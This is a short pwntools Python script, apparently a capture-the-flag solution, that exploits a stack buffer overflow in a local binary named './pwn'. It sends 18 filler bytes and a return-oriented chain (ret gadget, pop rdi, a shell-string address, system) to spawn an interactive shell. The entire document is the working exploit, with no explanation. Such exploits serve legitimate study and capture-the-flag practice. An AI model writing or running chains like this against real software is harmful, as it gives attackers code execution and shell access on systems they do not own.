from pwn import *
p = process('./pwn')
offset = 18
ret = 0x000000000040053e
pop_rdi = 0x0000000000400843
sh = 0x0000000000400872
system = 0x0400560
payload = b'a' * offset + p64(ret) + p64(pop_rdi) + p64(sh) + p64(system)
p.sendline(payload)
p.interactive()
